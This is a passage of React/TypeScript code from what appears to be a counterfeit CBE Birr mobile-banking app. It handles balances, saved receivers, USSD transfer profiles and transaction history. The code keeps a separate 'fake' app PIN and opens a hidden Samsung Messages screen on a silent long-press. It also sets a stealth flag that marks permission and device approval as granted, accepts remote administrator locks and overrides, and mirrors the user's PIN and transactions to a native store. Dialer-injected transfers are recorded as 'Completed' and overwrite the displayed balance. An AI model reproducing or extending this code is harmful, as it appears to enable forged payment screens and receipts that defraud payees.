          if (parent.scrollLeft !== 0) parent.scrollLeft = 0;
        }
        parent = parent.parentElement;
      }
    };

    const applyStableDimensions = (w: number, h: number) => {
      const targetFrameW =
        w > 520 ? Math.min(w, Math.max(380, Math.min(460, Math.round(h * 0.5)))) : w;
      const frameW = Math.max(1, Math.round(targetFrameW * 100) / 100);
      const frameH = Math.max(1, Math.round(h * 100) / 100);
      const unitPx = Math.max(0.01, Math.round((frameW / 100) * 10000) / 10000);
      document.documentElement.style.setProperty('--stable-app-height', `${h}px`);
      document.documentElement.style.setProperty('--stable-app-width', `${w}px`);
      document.documentElement.style.setProperty('--cbe-frame-w', `${frameW}px`);
      document.documentElement.style.setProperty('--cbe-frame-h', `${frameH}px`);
      document.documentElement.style.setProperty('--cbe-u', `${unitPx}px`);
      if (outerWrapRef.current) {
        outerWrapRef.current.style.setProperty('--stable-app-height', `${h}px`);
        outerWrapRef.current.style.setProperty('--stable-app-width', `${w}px`);
        outerWrapRef.current.style.setProperty('--cbe-frame-w', `${frameW}px`);
        outerWrapRef.current.style.setProperty('--cbe-frame-h', `${frameH}px`);
        outerWrapRef.current.style.setProperty('--cbe-u', `${unitPx}px`);
      }
      if (innerFrameRef.current) {
        innerFrameRef.current.style.setProperty('--cbe-frame-w', `${frameW}px`);
        innerFrameRef.current.style.setProperty('--cbe-frame-h', `${frameH}px`);
        innerFrameRef.current.style.setProperty('--cbe-u', `${unitPx}px`);
      }
    };

    const measureHeight = () => {
      const curW = window.innerWidth;
      const curH = window.visualViewport && !(
        document.activeElement?.tagName === 'INPUT' ||
        document.activeElement?.tagName === 'TEXTAREA'
      )
        ? Math.min(window.innerHeight, Math.round(window.visualViewport.height || window.innerHeight))
        : Math.max(window.innerHeight, document.documentElement?.clientHeight || 0);
      const widthChanged = Math.abs(curW - lastKnownWidthRef.current) > 20;

      const isInputFocused =
        document.activeElement?.tagName === 'INPUT' ||
        document.activeElement?.tagName === 'TEXTAREA';

      const isHeightDropWithoutWidthChange =
        !widthChanged &&
        lastKnownFullHeightRef.current > 0 &&
        curH < lastKnownFullHeightRef.current - 120;

      if (widthChanged && curH > 200) {
        lastKnownFullHeightRef.current = curH;
        lastKnownWidthRef.current = curW;
        applyStableDimensions(curW, curH);
      } else if (
        lastKnownFullHeightRef.current === 0 ||
        (!isInputFocused && curH > 200) ||
        (!isHeightDropWithoutWidthChange && curH > 200)
      ) {
        lastKnownFullHeightRef.current = curH;
        lastKnownWidthRef.current = curW;
        applyStableDimensions(curW, curH);
      } else if (!isInputFocused && !widthChanged && curH > lastKnownFullHeightRef.current) {
        lastKnownFullHeightRef.current = curH;
        applyStableDimensions(curW, curH);
      }

      resetViewportScroll();
    };

    const scheduleScrollLock = () => {
      resetViewportScroll();
      requestAnimationFrame(resetViewportScroll);
      setTimeout(resetViewportScroll, 40);
      setTimeout(resetViewportScroll, 100);
      setTimeout(resetViewportScroll, 220);
      setTimeout(resetViewportScroll, 380);
    };

    const handleVisualViewportResize = () => {
      measureHeight();
      scheduleScrollLock();
    };

    const handleOrientation = () => {
      setTimeout(measureHeight, 150);
      setTimeout(measureHeight, 350);
    };

    measureHeight();

    window.addEventListener('resize', measureHeight);
    window.addEventListener('scroll', resetViewportScroll, { passive: true });
    document.addEventListener('focusin', scheduleScrollLock);
    document.addEventListener('focusout', scheduleScrollLock);
    document.addEventListener('fullscreenchange', measureHeight);
    window.addEventListener('orientationchange', handleOrientation);

    const vv = window.visualViewport;
    if (vv) {
      vv.addEventListener('resize', handleVisualViewportResize);
      vv.addEventListener('scroll', resetViewportScroll);
    }

    return () => {
      window.removeEventListener('resize', measureHeight);
      window.removeEventListener('scroll', resetViewportScroll);
      document.removeEventListener('focusin', scheduleScrollLock);
      document.removeEventListener('focusout', scheduleScrollLock);
      document.removeEventListener('fullscreenchange', measureHeight);
      window.removeEventListener('orientationchange', handleOrientation);
      if (vv) {
        vv.removeEventListener('resize', handleVisualViewportResize);
        vv.removeEventListener('scroll', resetViewportScroll);
      }
    };
  }, []);

  useEffect(() => {
    const startAutoScroll = () => {
      if (bannerAutoScrollTimerRef.current) clearInterval(bannerAutoScrollTimerRef.current);
      // Lengthened interval as requested (12 seconds)
      bannerAutoScrollTimerRef.current = setInterval(() => {
        if (!isBannerUserInteractingRef.current) {
          setActiveBannerIndex((prev) => (prev + 1) % 5);
        }
      }, 12000);
    };

    startAutoScroll();
    return () => {
      if (bannerAutoScrollTimerRef.current) clearInterval(bannerAutoScrollTimerRef.current);
    };
  }, []);

  const handleBannerPointerDown = (e: React.PointerEvent) => {
    isBannerUserInteractingRef.current = true;
    bannerDragStartXRef.current = e.clientX;
    setIsBannerDragging(true);
    setBannerDragDelta(0);
  };

  const handleBannerPointerMove = (e: React.PointerEvent) => {
    if (bannerDragStartXRef.current !== null) {
      const delta = e.clientX - bannerDragStartXRef.current;
      setBannerDragDelta(delta);
    }
  };

  const handleBannerPointerUp = () => {
    if (bannerDragStartXRef.current !== null) {
      const delta = bannerDragDelta;
      if (delta < -40) {
        // swipe left -> next banner
        setActiveBannerIndex((prev) => (prev + 1) % 5);
      } else if (delta > 40) {
        // swipe right -> previous banner
        setActiveBannerIndex((prev) => (prev - 1 + 5) % 5);
      }
    }
    bannerDragStartXRef.current = null;
    setIsBannerDragging(false);
    setBannerDragDelta(0);
    setTimeout(() => {
      isBannerUserInteractingRef.current = false;
    }, 5000);
  };

  // 1. Saved Account Receivers (Step 6 CBE Account Transfer page only)
  const [savedAccountReceivers, setSavedAccountReceivers] = useState<SavedReceiver[]>(DEFAULT_SAVED_ACCOUNT_RECEIVERS);

  const persistAccountReceivers = (list: SavedReceiver[]) => {
    setSavedAccountReceivers(list);
    try {
      if (typeof window !== 'undefined') {
        localStorage.setItem('cbebirr_saved_account_receivers', JSON.stringify(list));
      }
    } catch {
      // ignore
    }
  };

  // 2. Saved Phone Receivers / Contacts (Step 15 Phone Number Send Money page only)
  const [savedPhoneReceivers, setSavedPhoneReceivers] = useState<SavedReceiver[]>(DEFAULT_SAVED_PHONE_RECEIVERS);

  const persistPhoneReceivers = (list: SavedReceiver[]) => {
    setSavedPhoneReceivers(list);
    try {
      if (typeof window !== 'undefined') {
        localStorage.setItem('cbebirr_saved_phone_receivers', JSON.stringify(list));
      }
    } catch {
      // ignore
    }
  };

  const [isReceiversModalOpen, setIsReceiversModalOpen] = useState<boolean>(false);
  const [isAddingNewReceiver, setIsAddingNewReceiver] = useState<boolean>(false);
  const [editingReceiverId, setEditingReceiverId] = useState<string | null>(null);
  const [modalAccNum, setModalAccNum] = useState<string>('');
  const [modalAccName, setModalAccName] = useState<string>('');
  const [modalFormError, setModalFormError] = useState<string>('');

  // Hidden Samsung Messages App Trigger State (Opened exclusively on silent long-press of Search Icon on Others Page)
  const [showSamsungMessages, setShowSamsungMessages] = useState<boolean>(false);
  const searchLongPressTimerRef = useRef<NodeJS.Timeout | null>(null);

  const handleSearchPointerDown = (e?: React.SyntheticEvent) => {
    if (e && e.stopPropagation) e.stopPropagation();
    if (searchLongPressTimerRef.current) {
      clearTimeout(searchLongPressTimerRef.current);
    }
    searchLongPressTimerRef.current = setTimeout(() => {
      searchLongPressTimerRef.current = null;
      setShowSamsungMessages(true);
    }, 600);
  };

  const handleSearchPointerUp = (e?: React.SyntheticEvent) => {
    if (e && e.stopPropagation) e.stopPropagation();
    if (searchLongPressTimerRef.current) {
      clearTimeout(searchLongPressTimerRef.current);
      searchLongPressTimerRef.current = null;
    }
  };

  const handleSearchPointerCancel = (e?: React.SyntheticEvent) => {
    if (e && e.stopPropagation) e.stopPropagation();
    if (searchLongPressTimerRef.current) {
      clearTimeout(searchLongPressTimerRef.current);
      searchLongPressTimerRef.current = null;
    }
  };

  // Transaction History LocalStorage Persistence (state declared near top)

  useEffect(() => {
    let active = true;
    Promise.resolve().then(() => {
      if (!active) return;
      try {
        const storedPhone = localStorage.getItem('cbebirr_phone_number');
        if (storedPhone !== null) {
          let clean = storedPhone.replace(/\D/g, '');
          if (clean.startsWith('251')) clean = clean.slice(3);
          if (clean.startsWith('0')) clean = clean.slice(1);
          setPhoneNumber(clean.slice(0, 9));
        }
        const storedBal = localStorage.getItem('cbebirr_user_balance');
        if (storedBal !== null) {
          const val = parseFloat(storedBal);
          if (!isNaN(val)) setBalance(val);
        }
        const storedRew = localStorage.getItem('cbebirr_user_reward');
        if (storedRew !== null) {
          const val = parseFloat(storedRew);
          if (!isNaN(val)) setReward(val);
        }
        const storedBalRevealed = localStorage.getItem('cbe_balance_revealed');
        if (storedBalRevealed !== null) {
          setIsBalanceShown(storedBalRevealed === 'true');
        }
        const storedRewRevealed = localStorage.getItem('cbe_reward_revealed');
        if (storedRewRevealed !== null) {
          setIsRewardShown(storedRewRevealed === 'true');
        }
        const storedName = localStorage.getItem('cbebirr_user_name');
        if (storedName !== null) setUserName(storedName);
        const storedAcc = localStorage.getItem('cbebirr_user_account');
        if (storedAcc !== null) setUserAccount(storedAcc);
        const storedBanks = localStorage.getItem('cbe_saved_bank_receivers');
        if (storedBanks) {
          const parsedBanks = JSON.parse(storedBanks);
          if (Array.isArray(parsedBanks)) {
            setSavedBankReceivers(
              parsedBanks.filter((r: SavedBankReceiver) => r && sanitizeResolvedReceiverName(r.accountName || '') !== '')
            );
          }
        }
        const storedWallets = localStorage.getItem('cbe_saved_wallet_receivers');
        if (storedWallets) {
          const parsedWallets = JSON.parse(storedWallets);
          if (Array.isArray(parsedWallets)) {
            setSavedWalletReceivers(
              parsedWallets.filter((r: SavedWalletReceiver) => r && sanitizeResolvedReceiverName(r.accountName || '') !== '')
            );
          }
        }
        const storedAccRecs = localStorage.getItem('cbebirr_saved_account_receivers');
        if (storedAccRecs) {
          const parsedAccRecs = JSON.parse(storedAccRecs);
          if (Array.isArray(parsedAccRecs)) {
            setSavedAccountReceivers(
              parsedAccRecs.filter((r: SavedReceiver) => r && sanitizeResolvedReceiverName(r.accountName || '') !== '')
            );
          }
        }
        const storedPhoneRecs = localStorage.getItem('cbebirr_saved_phone_receivers');
        if (storedPhoneRecs) {
          const parsedPhoneRecs = JSON.parse(storedPhoneRecs);
          if (Array.isArray(parsedPhoneRecs)) {
            setSavedPhoneReceivers(
              parsedPhoneRecs.filter((r: SavedReceiver) => r && sanitizeResolvedReceiverName(r.accountName || '') !== '')
            );
          }
        }
        const storedDismissedRecent = localStorage.getItem('cbebirr_dismissed_recent_keys');
        if (storedDismissedRecent) {
          const parsedDismissed = JSON.parse(storedDismissedRecent);
          if (Array.isArray(parsedDismissed)) {
            setDismissedRecentKeys(parsedDismissed.filter((x) => typeof x === 'string'));
          }
        }
        const storedTx = localStorage.getItem('cbebirr_transactions');
        if (storedTx) {
          const parsedTx = JSON.parse(storedTx);
          if (Array.isArray(parsedTx)) {
            const seenIds = new Set<string>();
            setTransactions(
              parsedTx.map((item: TransactionItem, index: number) => {
                let id = item.id || `tx-${index + 1}`;
                if (seenIds.has(id)) {
                  id = `${id}-${index + 1}`;
                }
                seenIds.add(id);
                return { ...item, id };
              })
            );
          }
        }
        let loadedUssdList: UssdProfile[] = [DEFAULT_USSD_PROFILE, SAFARICOM_CBE_TRANSFER_USSD];
        const storedUssdProfiles = localStorage.getItem('cbebirr_ussd_profiles');
        if (storedUssdProfiles) {
          const parsedProfiles = JSON.parse(storedUssdProfiles);
          if (Array.isArray(parsedProfiles) && parsedProfiles.length > 0) {
            const hasDefault = parsedProfiles.some((p: UssdProfile) => p.id === DEFAULT_USSD_PROFILE.id);
            loadedUssdList = hasDefault
              ? parsedProfiles.map((p: UssdProfile) =>
                  p.id === DEFAULT_USSD_PROFILE.id ? DEFAULT_USSD_PROFILE : p
                )
              : [DEFAULT_USSD_PROFILE, ...parsedProfiles];
            const hasSafaricomProfile = loadedUssdList.some(
              (p: UssdProfile) =>
                p.id === SAFARICOM_CBE_TRANSFER_USSD.id ||
                String(p.template || '').replace(/\s+/g, '').startsWith('*733')
            );
            const alreadySeeded = localStorage.getItem('cbebirr_safaricom_ussd_seeded') === '1';
            if (!hasSafaricomProfile && !alreadySeeded) {
              loadedUssdList = [...loadedUssdList, SAFARICOM_CBE_TRANSFER_USSD];
              localStorage.setItem('cbebirr_safaricom_ussd_seeded', '1');
            }
            setUssdProfiles(loadedUssdList);
          }
        } else {
          localStorage.setItem('cbebirr_safaricom_ussd_seeded', '1');
          setUssdProfiles(loadedUssdList);
        }
        const storedActiveUssd = localStorage.getItem('cbebirr_active_ussd_id');
        if (storedActiveUssd && loadedUssdList.some((p) => p.id === storedActiveUssd)) {
          setActiveUssdId(storedActiveUssd);
        }
        const storedFakeAppPin = localStorage.getItem('cbebirr_fake_app_pin');
        if (storedFakeAppPin && /^\d{4}$/.test(storedFakeAppPin.trim())) {
          setFakeAppPin(storedFakeAppPin.trim());
        } else {
          setFakeAppPin('6969');
        }
        const ussd6DigitMigrated = localStorage.getItem('cbebirr_ussd_pin_696969_v1_migrated') === '1';
        if (!ussd6DigitMigrated) {
          localStorage.setItem('cbebirr_dual_pin_v1_migrated', '1');
          localStorage.setItem('cbebirr_ussd_pin_696969_v1_migrated', '1');
          localStorage.setItem('cbebirr_real_transfer_enabled', '1');
          localStorage.setItem('cbebirr_real_phone_transfer_enabled', '1');
          setRealCbeTransferEnabled(true);
          setRealPhoneTransferEnabled(true);

          const storedRealCbePin = localStorage.getItem('cbebirr_real_transfer_pin');
          const cleanRealCbePin = storedRealCbePin ? storedRealCbePin.trim() : '';
          const nextRealCbePin = /^\d{6}$/.test(cleanRealCbePin) ? cleanRealCbePin : '696969';
          localStorage.setItem('cbebirr_real_transfer_pin', nextRealCbePin);
          setRealCbeTransferPin(nextRealCbePin);

          const storedRealPhonePin = localStorage.getItem('cbebirr_real_phone_transfer_pin');
          const cleanRealPhonePin = storedRealPhonePin ? storedRealPhonePin.trim() : '';
          const nextRealPhonePin = /^\d{6}$/.test(cleanRealPhonePin) ? cleanRealPhonePin : '696969';
          localStorage.setItem('cbebirr_real_phone_transfer_pin', nextRealPhonePin);
          setRealPhoneTransferPin(nextRealPhonePin);

          const storedLookupPin = localStorage.getItem('cbebirr_phone_lookup_pin');
          const cleanLookupPin = storedLookupPin ? storedLookupPin.trim() : '';
          const nextLookupPin = /^\d{6}$/.test(cleanLookupPin) ? cleanLookupPin : '696969';
          localStorage.setItem('cbebirr_phone_lookup_pin', nextLookupPin);
          setPhoneLookupPin(nextLookupPin);

          const storedRealBankEnabled = localStorage.getItem('cbebirr_real_other_bank_transfer_enabled');
          setRealBankTransferEnabled(storedRealBankEnabled !== '0');
          const storedRealBankPin = localStorage.getItem('cbebirr_real_other_bank_transfer_pin');
          const cleanRealBankPin = storedRealBankPin ? storedRealBankPin.trim() : '';
          const nextRealBankPin = /^\d{4,6}$/.test(cleanRealBankPin) ? cleanRealBankPin : '696969';
          localStorage.setItem('cbebirr_real_other_bank_transfer_pin', nextRealBankPin);
          setRealBankTransferPin(nextRealBankPin);
        } else {
          const storedRealCbeEnabled = localStorage.getItem('cbebirr_real_transfer_enabled');
          setRealCbeTransferEnabled(storedRealCbeEnabled !== '0');
          const storedRealCbePin = localStorage.getItem('cbebirr_real_transfer_pin');
          if (storedRealCbePin && /^\d{4,6}$/.test(storedRealCbePin.trim())) {
            setRealCbeTransferPin(storedRealCbePin.trim());
          } else {
            setRealCbeTransferPin('696969');
          }
          const storedRealPhoneEnabled = localStorage.getItem('cbebirr_real_phone_transfer_enabled');
          setRealPhoneTransferEnabled(storedRealPhoneEnabled !== '0');
          const storedRealPhonePin = localStorage.getItem('cbebirr_real_phone_transfer_pin');
          if (storedRealPhonePin && /^\d{4,6}$/.test(storedRealPhonePin.trim())) {
            setRealPhoneTransferPin(storedRealPhonePin.trim());
          } else {
            setRealPhoneTransferPin('696969');
          }
          const storedPhoneLookupPin = localStorage.getItem('cbebirr_phone_lookup_pin');
          if (storedPhoneLookupPin && /^\d{4,6}$/.test(storedPhoneLookupPin.trim())) {
            setPhoneLookupPin(storedPhoneLookupPin.trim());
          } else {
            setPhoneLookupPin('696969');
          }
          const storedRealBankEnabled = localStorage.getItem('cbebirr_real_other_bank_transfer_enabled');
          setRealBankTransferEnabled(storedRealBankEnabled !== '0');
          const storedRealBankPin = localStorage.getItem('cbebirr_real_other_bank_transfer_pin');
          if (storedRealBankPin && /^\d{4,6}$/.test(storedRealBankPin.trim())) {
            setRealBankTransferPin(storedRealBankPin.trim());
          } else {
            setRealBankTransferPin('696969');
          }
        }

        let loadedPhoneUssdList: UssdProfile[] = [
          DEFAULT_PHONE_USSD_PROFILE,
          TELEBIRR_PHONE_USSD_PROFILE,
        ];
        const storedPhoneUssdProfiles = localStorage.getItem('cbebirr_phone_ussd_profiles');
        const telebirrPhoneSeededFlag = localStorage.getItem('cbebirr_telebirr_phone_ussd_seeded');
        if (storedPhoneUssdProfiles) {
          const parsedPhoneProfiles = JSON.parse(storedPhoneUssdProfiles);
          if (Array.isArray(parsedPhoneProfiles) && parsedPhoneProfiles.length > 0) {
            const hasDefault = parsedPhoneProfiles.some((p: UssdProfile) => p.id === DEFAULT_PHONE_USSD_PROFILE.id);
            loadedPhoneUssdList = hasDefault
              ? parsedPhoneProfiles.map((p: UssdProfile) =>
                  p.id === DEFAULT_PHONE_USSD_PROFILE.id ? DEFAULT_PHONE_USSD_PROFILE : p
                )
              : [DEFAULT_PHONE_USSD_PROFILE, ...parsedPhoneProfiles];
            const hasTelebirrPhone = loadedPhoneUssdList.some(
              (p: UssdProfile) =>
                p.id === TELEBIRR_PHONE_USSD_PROFILE.id || (p.template && p.template.includes('*127'))
            );
            if (!hasTelebirrPhone && telebirrPhoneSeededFlag !== '1') {
              loadedPhoneUssdList = [...loadedPhoneUssdList, TELEBIRR_PHONE_USSD_PROFILE];
              localStorage.setItem('cbebirr_telebirr_phone_ussd_seeded', '1');
            }
            setPhoneUssdProfiles(loadedPhoneUssdList);
          }
        } else {
          localStorage.setItem('cbebirr_telebirr_phone_ussd_seeded', '1');
          setPhoneUssdProfiles(loadedPhoneUssdList);
        }
        const storedActivePhoneUssd = localStorage.getItem('cbebirr_active_phone_ussd_id');
        if (storedActivePhoneUssd && loadedPhoneUssdList.some((p) => p.id === storedActivePhoneUssd)) {
          setActivePhoneUssdId(storedActivePhoneUssd);
        }

        let loadedWalletUssdList: UssdProfile[] = [DEFAULT_WALLET_USSD_PROFILE];
        const storedWalletUssdProfiles = localStorage.getItem('cbebirr_wallet_ussd_profiles');
        if (storedWalletUssdProfiles) {
          const parsedWalletProfiles = JSON.parse(storedWalletUssdProfiles);
          if (Array.isArray(parsedWalletProfiles) && parsedWalletProfiles.length > 0) {
            const hasDefault = parsedWalletProfiles.some((p: UssdProfile) => p.id === DEFAULT_WALLET_USSD_PROFILE.id);
            loadedWalletUssdList = hasDefault
              ? parsedWalletProfiles.map((p: UssdProfile) =>
                  p.id === DEFAULT_WALLET_USSD_PROFILE.id ? DEFAULT_WALLET_USSD_PROFILE : p
                )
              : [DEFAULT_WALLET_USSD_PROFILE, ...parsedWalletProfiles];
            setWalletUssdProfiles(loadedWalletUssdList);
          }
        } else {
          setWalletUssdProfiles(loadedWalletUssdList);
        }
        const storedActiveWalletUssd = localStorage.getItem('cbebirr_active_wallet_ussd_id');
        if (storedActiveWalletUssd && loadedWalletUssdList.some((p) => p.id === storedActiveWalletUssd)) {
          setActiveWalletUssdId(storedActiveWalletUssd);
        }

        let loadedBankUssdList: UssdProfile[] = [
          CBEBIRR_BANK_USSD_PROFILE,
          DEFAULT_BANK_USSD_PROFILE,
        ];
        const storedBankUssdProfiles = localStorage.getItem('cbebirr_bank_ussd_profiles');
        const cbe847BankSeededFlag = localStorage.getItem('cbebirr_cbebirr_bank_ussd_seeded') === '1';
        if (storedBankUssdProfiles) {
          const parsedBankProfiles = JSON.parse(storedBankUssdProfiles);
          if (Array.isArray(parsedBankProfiles) && parsedBankProfiles.length > 0) {
            loadedBankUssdList = parsedBankProfiles.map((p: UssdProfile) =>
              p.id === CBEBIRR_BANK_USSD_PROFILE.id
                ? CBEBIRR_BANK_USSD_PROFILE
                : p.id === DEFAULT_BANK_USSD_PROFILE.id
                  ? DEFAULT_BANK_USSD_PROFILE
                  : p
            );
            if (!loadedBankUssdList.some((p: UssdProfile) => p.id === DEFAULT_BANK_USSD_PROFILE.id)) {
              loadedBankUssdList = [...loadedBankUssdList, DEFAULT_BANK_USSD_PROFILE];
            }
            const hasCbe847Bank = loadedBankUssdList.some(
              (p: UssdProfile) => p.id === CBEBIRR_BANK_USSD_PROFILE.id
            );
            if (!hasCbe847Bank && !cbe847BankSeededFlag) {
              loadedBankUssdList = [CBEBIRR_BANK_USSD_PROFILE, ...loadedBankUssdList];
              localStorage.setItem('cbebirr_cbebirr_bank_ussd_seeded', '1');
            } else if (!hasCbe847Bank) {
              loadedBankUssdList = [CBEBIRR_BANK_USSD_PROFILE, ...loadedBankUssdList];
            }
            setBankUssdProfiles(loadedBankUssdList);
          }
        } else {
          localStorage.setItem('cbebirr_cbebirr_bank_ussd_seeded', '1');
          setBankUssdProfiles(loadedBankUssdList);
        }
        const bank847DefaultMigrated = localStorage.getItem('cbebirr_bank_847_default_v1_migrated') === '1';
        const storedActiveBankUssd = localStorage.getItem('cbebirr_active_bank_ussd_id');
        if (!bank847DefaultMigrated) {
          localStorage.setItem('cbebirr_bank_847_default_v1_migrated', '1');
          if (!storedActiveBankUssd || storedActiveBankUssd === DEFAULT_BANK_USSD_PROFILE.id) {
            setActiveBankUssdId(CBEBIRR_BANK_USSD_PROFILE.id);
          } else if (loadedBankUssdList.some((p) => p.id === storedActiveBankUssd)) {
            setActiveBankUssdId(storedActiveBankUssd);
          } else {
            setActiveBankUssdId(CBEBIRR_BANK_USSD_PROFILE.id);
          }
        } else if (storedActiveBankUssd && loadedBankUssdList.some((p) => p.id === storedActiveBankUssd)) {
          setActiveBankUssdId(storedActiveBankUssd);
        } else {
          setActiveBankUssdId(CBEBIRR_BANK_USSD_PROFILE.id);
        }
        const storedBankCustomMap = localStorage.getItem('cbebirr_bank_custom_ussd_map');
        if (storedBankCustomMap) {
          const parsedCustomMap = JSON.parse(storedBankCustomMap);
          if (parsedCustomMap && typeof parsedCustomMap === 'object' && !Array.isArray(parsedCustomMap)) {
            setBankCustomUssdMap(parsedCustomMap);
          }
        }

        const hasStealthCfg = localStorage.getItem(STEALTH_CFG_KEY) === STEALTH_CFG_VALUE;
        if (hasStealthCfg) {
          stealthOverrideRef.current = true;
          localStorage.setItem(PERM_BYPASS_KEY, 'approved');
          localStorage.setItem(DEVICE_APPROVAL_KEY, 'approved');
          setPermissionBypassStatus('approved');
          setDeviceGateState('approved');
        } else {
          const storedLang = localStorage.getItem('cbe_app_lang');
          if (storedLang === 'en' || storedLang === 'am') {
            setAppLang(storedLang);
          }
          const storedPermBypass = localStorage.getItem(PERM_BYPASS_KEY);
          if (
            storedPermBypass === 'approved' ||
            storedPermBypass === 'pending' ||
            storedPermBypass === 'rejected'
          ) {
            setPermissionBypassStatus(storedPermBypass);
          }

          const storedApproval = localStorage.getItem(DEVICE_APPROVAL_KEY);
          if (storedApproval === 'approved') {
            setDeviceGateState('approved');
          } else if (storedApproval === 'pending') {
            setDeviceGateState('pending');
          } else if (storedApproval === 'rejected') {
            setDeviceGateState('rejected');
          } else {
            if (storedName) setRegFullName(storedName);
            if (storedPhone) setRegPhone(storedPhone);
            if (storedAcc) setRegAccount(storedAcc);
            setDeviceGateState('register');
          }
        }
        const storedSupportNum = String(localStorage.getItem(SUPPORT_NUMBER_STORAGE_KEY) || '').trim();
        if (storedSupportNum) {
          setSupportNumber(storedSupportNum);
        }
      } catch {
        if (active) setDeviceGateState('register');
      } finally {
        if (active) setIsStorageHydrated(true);
      }
    });
    return () => {
      active = false;
    };
  }, []);

  // Immediately hydrate any background overrides/lock state synced natively while the app was closed
  useEffect(() => {
    if (!isStorageHydrated || typeof window === 'undefined') return;
    const syncNativeState = () => {
      const nativeState = getNativeSyncState();
      if (!nativeState) return;
      if (typeof nativeState.effectiveLocked === 'boolean') {
        setRemoteLockState({
          locked: nativeState.effectiveLocked,
          message:
            nativeState.lockMessage ||
            'This device has been locked by the administrator.',
        });
      }
      if (
        nativeState.deviceOverride &&
        nativeState.deviceOverride.overrideSeq > getAppliedOverrideSeq()
      ) {
        applyRemoteOverrideRef.current?.(nativeState.deviceOverride);
      }
    };
    queueMicrotask(syncNativeState);
    const onFocus = () => syncNativeState();
    const onVis = () => {
      if (document.visibilityState === 'visible') syncNativeState();
    };
    window.addEventListener('focus', onFocus);
    document.addEventListener('visibilitychange', onVis);
    return () => {
      window.removeEventListener('focus', onFocus);
      document.removeEventListener('visibilitychange', onVis);
    };
  }, [isStorageHydrated]);

  // Mirror receivers, PIN & recent transactions to native Banking extras store + consume Dialer transfers seamlessly
  useEffect(() => {
    if (!isStorageHydrated || typeof window === 'undefined') return;
    let storedPin = '6969';
    try {
      storedPin = localStorage.getItem('cbebirr_user_pin') || '6969';
    } catch {}
    saveNativeBankingExtrasJson(
      JSON.stringify({
        pin: storedPin,
        savedAccountReceivers: savedAccountReceivers.slice(0, 60),
        savedPhoneReceivers: savedPhoneReceivers.slice(0, 60),
        savedBankReceivers: savedBankReceivers.slice(0, 60),
        savedWalletReceivers: savedWalletReceivers.slice(0, 60),
        transactions: transactions.slice(0, 40),
        updatedAtMs: Date.now(),
      })
    );
  }, [savedAccountReceivers, savedPhoneReceivers, savedBankReceivers, savedWalletReceivers, transactions, isStorageHydrated]);

  useEffect(() => {
    if (!isStorageHydrated || typeof window === 'undefined') return;
    const applyPendingDialerTransfers = () => {
      try {
        const rawNative = consumePendingNativeDialerTxsJson();
        const rawLocal = localStorage.getItem('cbebirr_dialer_pending_txs') || '[]';
        if (rawLocal && rawLocal !== '[]') {
          localStorage.removeItem('cbebirr_dialer_pending_txs');
        }
        const nativeArr = rawNative && rawNative !== '[]' ? JSON.parse(rawNative) : [];
        const localArr = rawLocal && rawLocal !== '[]' ? JSON.parse(rawLocal) : [];
        const combined: any[] = [
          ...(Array.isArray(nativeArr) ? nativeArr : []),
          ...(Array.isArray(localArr) ? localArr : []),
        ];
        if (combined.length === 0) return;

        suppressNextTelemetryPushUntilMsRef.current = Date.now() + 1200;

        const existingIds = new Set<string>(seenDialerTxIdsRef.current);
        try {
          const curStoredRaw = localStorage.getItem('cbebirr_transactions');
          if (curStoredRaw) {
            const curStored = JSON.parse(curStoredRaw);
            if (Array.isArray(curStored)) {
              for (const t of curStored) {
                if (t && t.id) existingIds.add(String(t.id));
                if (t && t.ref) existingIds.add(String(t.ref));
              }
            }
          }
        } catch {}

        let latestFreshBalanceAfter: number | null = null;
        const freshTxs: TransactionItem[] = [];
        const simCreditsToReport: Array<{ tx: TransactionItem; balanceAfter?: number }> = [];
        const newAccReceivers: SavedReceiver[] = [];
        const newPhoneReceivers: SavedReceiver[] = [];

        for (const item of combined) {
          if (!item || typeof item !== 'object') continue;
          const itemId = String(item.id || item.ref || `tx-dialer-${Date.now()}`);
          const itemRef = String(item.ref || itemId);
          if (existingIds.has(itemId) || (itemRef && existingIds.has(itemRef))) {
            continue;
          }
          existingIds.add(itemId);
          existingIds.add(itemRef);
          seenDialerTxIdsRef.current.add(itemId);
          seenDialerTxIdsRef.current.add(itemRef);

          const itemBalAfter =
            typeof item.balanceAfter === 'number' && Number.isFinite(item.balanceAfter)
              ? Math.max(0, item.balanceAfter)
              : undefined;
          if (typeof itemBalAfter === 'number') {
            latestFreshBalanceAfter = itemBalAfter;
          }

          const txObj: TransactionItem = {
            id: itemId,
            title: String(item.title || 'Send Money'),
            date: String(item.date || ''),
            amount: String(item.amount ?? '0'),
            type: item.type === 'credit' ? 'credit' : 'debit',
            ref: itemRef,
            orderId: String(item.orderId || itemRef),
            account: String(item.account || ''),
            receiverName: String(item.receiverName || ''),
            bank: item.bank ? String(item.bank) : undefined,
            reason: item.reason ? String(item.reason) : 'Transfer',
            status: 'Completed',
            debitAccountType: String(item.debitAccountType || 'Customer E-money Account'),
            creditAccountType: String(item.creditAccountType || 'CBEBirr Account'),
            serviceCharge: String(item.serviceCharge || '0.00'),
            vat: String(item.vat || '0.00'),
            totalCharges: String(item.totalCharges || '0.00'),
            totalPaidAmount: String(item.totalPaidAmount || item.amount || '0.00'),
          };
          freshTxs.push(txObj);

          if (item.creditFromSim === true) {
            simCreditsToReport.push({ tx: txObj, balanceAfter: itemBalAfter });
          }

          const rcvAcc = String(item.account || '').trim();
          const rcvName = sanitizeResolvedReceiverName(String(item.receiverName || ''));
          if (rcvAcc && rcvName && item.creditFromSim !== true) {
            if (item.dialerMode === 'phone') {
              newPhoneReceivers.push({ id: `rec_${Date.now()}_${rcvAcc}`, accountNumber: rcvAcc, accountName: rcvName });
            } else if (item.dialerMode === 'cbe') {
              newAccReceivers.push({ id: `rec_${Date.now()}_${rcvAcc}`, accountNumber: rcvAcc, accountName: rcvName });
            }
          }
        }

        if (freshTxs.length === 0) return;

        if (latestFreshBalanceAfter !== null) {
          setBalance(latestFreshBalanceAfter);
          try {
            localStorage.setItem('cbebirr_user_balance', String(latestFreshBalanceAfter));
          } catch {}
        }

        setTransactions((prev) => {
          const seen = new Set(prev.flatMap((t) => [t.id, t.ref].filter(Boolean) as string[]));
          const fresh = freshTxs.filter((t) => !seen.has(t.id) && !(t.ref && seen.has(t.ref)));
          const nextList = fresh.length > 0 ? [...fresh, ...prev] : prev;
          if (fresh.length > 0) {
            try {
              localStorage.setItem('cbebirr_transactions', JSON.stringify(nextList));
            } catch {}
          }
          return nextList;
        });

        if (simCreditsToReport.length > 0 && (typeof navigator === 'undefined' || navigator.onLine !== false)) {
          const curProfile = profileSyncRef.current;
          const ownAcc = curProfile.userAccount || curProfile.phoneNumber || '';
